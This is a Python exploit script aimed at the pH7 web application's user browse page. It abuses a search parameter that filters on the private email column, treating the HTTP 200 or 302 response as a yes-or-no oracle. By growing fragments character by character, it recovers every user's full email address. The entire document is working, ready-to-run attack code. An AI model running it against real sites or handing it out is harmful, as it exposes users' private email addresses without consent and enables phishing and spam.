
import requests
import sys
if len(sys.argv) != 3:
    print("[+]Usage: python3 email_enum.py <target> <port>")
    sys.exit(1)
session = requests.Session()
target = sys.argv[1]
port = sys.argv[2]
L = [
    'a','b','c','d','e','f','g','h','i','j','k','l','m',
    'n','o','p','q','r','s','t','u','v','w','x','y','z',
    '0','1','2','3','4','5','6','7','8','9',
    '.','-','@'
]
# The search filters on the private email column with LIKE '%text%'.
# A match loads the page (200); no match redirects away (302). That is the oracle.
def matches(text):
    url = "http://%s:%s/ph7/user/browse/index?mail=%s" % (target, port, text)
    r = session.get(url=url, allow_redirects=False, verify=False)
    return r.status_code == 200
print("[*] Target: http://%s:%s/ph7/user/browse/index" % (target, port))
print("[*] Looking for emails, please wait...\n")
# Start from every single character that exists in some email.
queue = [c for c in L if matches(c)]
seen = set(queue)
emails = []
while queue:
    fragment = queue.pop()
    # Try growing the fragment by one character on the left and on the right.
    longer = []
    for c in L:
        if (fragment + c) in seen or matches(fragment + c):
            longer.append(fragment + c)
        if (c + fragment) in seen or matches(c + fragment):
            longer.append(c + fragment)
    for bigger in longer:
        if bigger not in seen:
            seen.add(bigger)
            queue.append(bigger)
    # A fragment that cannot grow either way is a complete email address.
    if not longer:
        emails.append(fragment)
        print("[+]Found:", fragment)
print("\n[+]Recovered %s email(s):" % len(emails))
for address in sorted(emails):
    print("   ", address)